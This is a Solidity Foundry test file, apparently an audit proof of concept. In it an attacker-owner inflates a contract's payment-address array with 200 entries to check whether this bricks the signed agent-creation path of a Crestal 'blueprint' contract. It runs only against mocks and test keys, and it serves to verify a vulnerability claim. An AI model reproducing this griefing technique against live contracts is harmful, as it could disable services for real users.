// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9007_L07_r1 is ExhibitHarness {
    function _sigCallData(bytes32 pid) private view returns (bytes memory) {
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)")),
            pid,
            prop,
            address(0),
            url,
            address(mockToken),
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address signer = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);
        address attacker = address(0xA77AC);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: register payment token, set cost, fund and approve signer.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Legitimate WithSig operation before the attack.
        bytes32 pidBefore = keccak256("project-before-l07");
        vm.prank(relayer);
        bool okBefore = _probe("withSig", address(blueprint), _sigCallData(pidBefore));
        assertTrue(okBefore, "before probe failed");

        // Attacker (now owner) inflates the append-only payment address array.
        blueprint.transferOwnership(attacker);
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 200; i++) {
            blueprint.addPaymentAddress(address(uint160(1000 + i)));
        }
        blueprint.removePaymentAddress(address(uint160(1000)));
        vm.stopPrank();

        // Fresh legitimate WithSig operation after the attack.
        bytes32 pidAfter = keccak256("project-after-l07");
        vm.prank(relayer);
        bool okAfter = _probe("withSig", address(blueprint), _sigCallData(pidAfter));

        // Claim: inflated array bricks the WithSig path. If it still works, the claim fails.
        assertFalse(okAfter, "WithSig path not bricked by payment-address array inflation");
    }
}
